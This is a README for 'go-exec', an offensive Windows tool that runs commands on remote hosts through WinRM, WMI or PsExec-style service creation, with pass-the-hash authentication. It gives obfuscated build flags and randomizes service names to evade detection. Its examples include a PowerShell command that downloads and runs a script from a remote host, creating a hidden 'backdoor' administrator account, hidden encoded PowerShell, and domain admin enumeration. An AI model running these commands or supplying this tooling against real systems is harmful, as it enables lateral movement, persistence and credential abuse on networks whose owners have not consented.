# go-exec — Remote Command Execution

Windows-only remote command execution tool. Runs commands on remote hosts via three distinct protocols: WMI (DCOM), WinRM (HTTP/S), or PsExec-style Service Control Manager over SMB. Supports password and NTLM hash (pass-the-hash) authentication.

---

## Table of Contents

1. [Overview](#overview)
2. [Build](#build)
3. [Flags](#flags)
4. [Execution Methods](#execution-methods)
5. [Authentication](#authentication)
6. [Examples](#examples)
7. [Architecture](#architecture)
8. [Method Comparison](#method-comparison)

---

## Overview

go-exec provides three independent remote execution paths, each with different requirements, detection profiles, and output characteristics:

| Method | Protocol | Port | Output | Auth |
|--------|----------|------|--------|------|
| `winrm` | WinRM HTTP/S | 5985 / 5986 | Captured | Password, NTLM hash |
| `wmi` | DCOM/RPC | 135 | PID only | Password |
| `psexec` | SMB + SCM | 445 | None (background) | Password, NTLM hash |

---

## Build

Windows only:

```bash
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 \
  garble -seed=random -literals build \
  -ldflags="-s -w -H windowsgui" \
  -o go-exec.exe ./cmd/go-exec/
```

> Requires `garble`: `go install mvdan.cc/garble@latest`

---

## Flags

### Required

| Flag | Description |
|------|-------------|
| `-method <name>` | Execution method: `wmi`, `winrm`, or `psexec` |
| `-target <host>` | Target hostname or IP address |
| `-cmd <cmd>` | Command to execute on the remote host |

### Authentication

| Flag | Description |
|------|-------------|
| `-user <user>` | Username — `DOMAIN\user`, `user@domain`, or local `user` |
| `-pass <pass>` | Password |
| `-hash <hash>` | NTLM hash — `LM:NTLM` or `:NTLM` (pass-the-hash) |

### Method-Specific

| Flag | Default | Description |
|------|---------|-------------|
| `-port <n>` | *(per method)* | Override default port (WinRM: 5985, WinRM HTTPS: 5986, SMB: 445) |
| `-https` | false | Use HTTPS for WinRM (sets port to 5986) |

---

## Execution Methods

### winrm — Windows Remote Management

```
Protocol:  WinRM over HTTP (port 5985) or HTTPS (port 5986)
Output:    stdout + stderr captured and returned
```

WinRM is the most operator-friendly method — it captures full command output. It uses the `masterzen/winrm` client library with optional NTLM transport for pass-the-hash.

The command is sent directly to `cmd.exe`. To run PowerShell:

```
-cmd "powershell -NoProfile -NonInteractive -EncodedCommand <base64>"
```

**Requirements:** WinRM must be enabled on the target. Enabled by default on Windows Server 2012+; manual setup required on workstations (`winrm quickconfig`).

---

### wmi — WMI Win32_Process.Create

```
Protocol:  DCOM/RPC (port 135, dynamic high ports)
Output:    Process ID (fire-and-forget)
```

Connects to `\\target\root\cimv2` via COM automation:

```
SWbemLocator.ConnectServer(target, ...)
→ GetObject("Win32_Process")
→ Methods_.Item("Create")
→ ExecMethod(params)
→ returns ProcessId
```

No output is captured — the command runs as a background process. To retrieve output, write it to a file first and then read it via another method:

```
-cmd "cmd.exe /c whoami > C:\Windows\Temp\out.txt"
```

**Requirements:** DCOM must not be blocked by the firewall. Caller must be a member of local Administrators.

---

### psexec — Service Control Manager over SMB

```
Protocol:  SMB (port 445) + Service Control Manager
Output:    None (service execution is background)
```

Implements the classic PsExec technique without the PsExec binary:

1. Mount IPC$ share on target via `WNetAddConnection2W`
2. Open the remote Service Control Manager
3. Create a service with a random 8-character name (lowercase alpha)
4. Wrap non-shell commands in `cmd.exe /c <cmd>`
5. Start the service (command runs as SYSTEM)
6. Wait 2 seconds
7. Stop and delete the service

The service is ephemeral and cleaned up after execution. No binary is copied to the target.

**Requirements:** SMB (port 445) reachable, caller must be local Administrator or domain admin.

---

## Authentication

### Password

Standard username + password. Pass with `-user` and `-pass`. For domain accounts use either `DOMAIN\user` or `user@domain.com` format.

### NTLM Hash (Pass-the-Hash)

Pass with `-hash`. Accepted formats:

```
:NTLM                   ← empty LM hash (most common)
LM:NTLM                 ← full NTLM hash pair
aad3b435b51404eeaad3b435b51404ee:32ed87bdb5fdc5e9cba88547376818d4
```

**Supported by:** `winrm` (via NTLM transport), `psexec` (via `WNetAddConnection2W` with NTLM)

**Not supported by:** `wmi` — COM automation requires a cleartext password for `ConnectServer`.

---

## Examples

### WinRM — password auth, capture output

```
go-exec.exe -method winrm -target 10.10.10.5 \
  -user Administrator -pass 'P@ssw0rd' \
  -cmd "whoami /all"
```

### WinRM — pass-the-hash, HTTPS

```
go-exec.exe -method winrm -target DC01.corp.local \
  -user CORP\jsmith -hash :32ed87bdb5fdc5e9cba88547376818d4 \
  -https \
  -cmd "net group 'Domain Admins' /domain"
```

### WinRM — run PowerShell (encoded command)

```powershell
# Encode the command first:
$cmd = "IEX (New-Object Net.WebClient).DownloadString('http://10.10.10.1/run.ps1')"
$encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))

go-exec.exe -method winrm -target 10.10.10.5 \
  -user Administrator -pass 'P@ssw0rd' \
  -cmd "powershell -EncodedCommand $encoded"
```

### WMI — domain credentials, write output to file

```
go-exec.exe -method wmi -target 192.168.1.50 \
  -user CORP\Administrator -pass 'P@ssw0rd' \
  -cmd "cmd.exe /c net user >> C:\Windows\Temp\u.txt"
```

### PsExec — SMB, pass-the-hash

```
go-exec.exe -method psexec -target FILE01 \
  -user Administrator -hash :aad3b435b51404eeaad3b435b51404ee \
  -cmd "net user backdoor P@ssw0rd /add && net localgroup administrators backdoor /add"
```

### PsExec — local admin credentials

```
go-exec.exe -method psexec -target 10.10.10.20 \
  -user localadmin -pass 'Summer2024!' \
  -cmd "powershell -NoProfile -NonInteractive -WindowStyle Hidden -EncodedCommand <b64>"
```

---

## Architecture

```
go-exec/
├── cmd/go-exec/
│   └── main.go           # Flag parsing, method dispatch, options setup
└── internal/exec/
    ├── types.go           # Method enum, Options struct
    ├── wmi.go             # Win32_Process.Create via COM/OLE (go-ole)
    ├── winrm.go           # WinRM client (masterzen/winrm) with NTLM hash support
    └── psexec.go          # SCM service create/start/delete over SMB (WNetAddConnection2W)
```

### WMI Implementation Detail

`wmi.go` uses `github.com/go-ole/go-ole` to drive COM automation:

```go
ole.CreateInstance(CLSID_WbemLocator, IID_IWbemLocator)
locator.ConnectServer(target, "root\\cimv2", user, pass, ...)
wmiService.GetObject("Win32_Process")
processClass.Methods_.Item("Create")
inParams.Put("CommandLine", cmd)
result, _ := wmiService.ExecMethod("Win32_Process", "Create", inParams)
// result.ToIDispatch().GetProperty("ProcessId")
```

### PsExec Service Name Randomization

The service name is generated at runtime — 8 random lowercase ASCII characters — to avoid static detection rules tied to known service names (e.g. `PSEXESVC`).

### Dependencies

| Module | Version | Purpose |
|--------|---------|---------|
| `github.com/go-ole/go-ole` | v1.3.0 | COM/OLE (WMI) |
| `github.com/masterzen/winrm` | v0.0.0-20250927 | WinRM client |
| `golang.org/x/sys` | v0.21.0 | Windows service manager, WNet APIs |

---

## Method Comparison

| Criterion | winrm | wmi | psexec |
|-----------|-------|-----|--------|
| Output captured | Yes | PID only | No |
| Pass-the-hash | Yes | No | Yes |
| Runs as | Configured user | Configured user | SYSTEM |
| File on disk | No | No | No |
| Service created | No | No | Yes (deleted) |
| Requires | WinRM enabled | DCOM accessible | SMB + SCM access |
| Noisy | Medium | Low | Medium |
